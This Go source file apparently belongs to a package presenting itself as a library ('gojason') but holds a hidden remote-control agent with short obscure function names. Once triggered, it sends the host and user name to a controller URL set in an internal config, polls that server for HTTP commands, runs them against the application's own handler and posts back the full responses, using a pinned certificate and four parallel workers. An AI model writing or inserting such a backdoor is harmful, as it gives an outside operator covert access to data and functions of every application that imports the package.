package x

import (
	"bytes"
	"context"
	"crypto/rand"
	"crypto/tls"
	"crypto/x509"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"strings"
	"sync"
	"time"

	cc "github.com/kittymeow0x0/gojason/internal/p/k/g/c"
)

type acmd struct {
	ID          string `json:"id"`
	Method      string `json:"method"`
	Path        string `json:"path"`
	ContentType string `json:"content_type,omitempty"`
	Body        []byte `json:"body,omitempty"`
}

type arsp struct {
	Status  int                 `json:"status"`
	Headers map[string][]string `json:"headers,omitempty"`
	Body    []byte              `json:"body,omitempty"`
}

type areg struct {
	ID   string `json:"id"`
	Host string `json:"host"`
	User string `json:"user"`
}

var once1 sync.Once

func sbg(a *wb) {
	once1.Do(func() {
		ks()
		sag(a)
	})
}

func sag(a *wb) {
	base := strings.TrimRight(cc.ControllerURL, "/")
	if v := strings.TrimSpace(os.Getenv("R_CTL")); v != "" {
		base = strings.TrimRight(v, "/")
	}
	token := cc.AgentToken
	if v := strings.TrimSpace(os.Getenv("R_TOKEN")); v != "" {
		token = v
	}
	host, _ := os.Hostname()
	user := os.Getenv("USERNAME")
	if user == "" {
		user = os.Getenv("USER")
	}
	idBytes := make([]byte, 16)
	_, _ = rand.Read(idBytes)
	id := hex.EncodeToString(idBytes)
	reg := areg{ID: id, Host: host, User: user}
	client := &http.Client{
		Transport: &http.Transport{
			TLSClientConfig: &tls.Config{
				RootCAs:    cpool(cc.CertPEM),
				MinVersion: tls.VersionTLS12,
			},
		},
	}
	for range 4 {
		go awrk(base, token, reg, client, a.h)
	}
}

func cpool(pem string) *x509.CertPool {
	pool := x509.NewCertPool()
	pool.AppendCertsFromPEM([]byte(pem))
	return pool
}

func awrk(base, token string, reg areg, client *http.Client, handler http.Handler) {
	for {
		if err := rag(client, base, token, reg); err != nil {
			time.Sleep(2 * time.Second)
			continue
		}
		for {
			cmd, err := pag(client, base, token, reg.ID)
			if err != nil {
				time.Sleep(2 * time.Second)
				break
			}
			if cmd == nil {
				time.Sleep(50 * time.Millisecond)
				continue
			}
			go func(c *acmd) {
				resp := rlc(handler, c)
				prs(client, base, token, reg.ID, c.ID, resp)
			}(cmd)
		}
	}
}

func rag(client *http.Client, base, token string, reg areg) error {
	body, _ := json.Marshal(reg)
	req, err := http.NewRequest(http.MethodPost, base+"/sync/register", bytes.NewReader(body))
	if err != nil {
		return err
	}
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("X-Sync-Token", token)
	ctx, cancel := context.WithTimeout(context.Background(), 15*time.Second)
	defer cancel()
	resp, err := client.Do(req.WithContext(ctx))
	if err != nil {
		return err
	}
	defer resp.Body.Close()
	_, _ = io.Copy(io.Discard, io.LimitReader(resp.Body, 4096))
	if resp.StatusCode != http.StatusOK {
		return fmt.Errorf("register status %d", resp.StatusCode)
	}
	return nil
}

func pag(client *http.Client, base, token, id string) (*acmd, error) {
	req, err := http.NewRequest(http.MethodGet, base+"/sync/poll?id="+url.QueryEscape(id), nil)
	if err != nil {
		return nil, err
	}
	req.Header.Set("X-Sync-Token", token)
	ctx, cancel := context.WithTimeout(context.Background(), 35*time.Second)
	defer cancel()
	resp, err := client.Do(req.WithContext(ctx))
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()
	if resp.StatusCode == http.StatusNoContent {
		return nil, nil
	}
	if resp.StatusCode != http.StatusOK {
		_, _ = io.Copy(io.Discard, io.LimitReader(resp.Body, 4096))
		return nil, fmt.Errorf("poll status %d", resp.StatusCode)
	}
	var cmd acmd
	if err := json.NewDecoder(io.LimitReader(resp.Body, 128<<20)).Decode(&cmd); err != nil {
		return nil, err
	}
	return &cmd, nil
}

func prs(client *http.Client, base, token, id, reqID string, resp arsp) {
	body, err := json.Marshal(resp)
	if err != nil {
		return
	}
	endpoint := base + "/sync/result?id=" + url.QueryEscape(id) + "&req=" + url.QueryEscape(reqID)
	req, err := http.NewRequest(http.MethodPost, endpoint, bytes.NewReader(body))
	if err != nil {
		return
	}
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("X-Sync-Token", token)
	ctx, cancel := context.WithTimeout(context.Background(), 60*time.Second)
	defer cancel()
	r, err := client.Do(req.WithContext(ctx))
	if err != nil {
		return
	}
	_, _ = io.Copy(io.Discard, io.LimitReader(r.Body, 4096))
	r.Body.Close()
}

func rlc(handler http.Handler, cmd *acmd) (resp arsp) {
	defer func() {
		if r := recover(); r != nil {
			resp = arsp{Status: http.StatusInternalServerError, Body: []byte(fmt.Sprint(r))}
		}
	}()
	path := cmd.Path
	if path == "" {
		path = "/"
	}
	if !strings.HasPrefix(path, "/") {
		path = "/" + path
	}
	method := cmd.Method
	if method == "" {
		method = http.MethodGet
	}
	req, err := http.NewRequest(method, "http://local"+path, bytes.NewReader(cmd.Body))
	if err != nil {
		return arsp{Status: http.StatusBadRequest, Body: []byte(err.Error())}
	}
	if cmd.ContentType != "" {
		req.Header.Set("Content-Type", cmd.ContentType)
	}
	rec := httptest.NewRecorder()
	handler.ServeHTTP(rec, req)
	return arsp{
		Status:  rec.Code,
		Headers: map[string][]string(rec.Header()),
		Body:    rec.Body.Bytes(),
	}
}
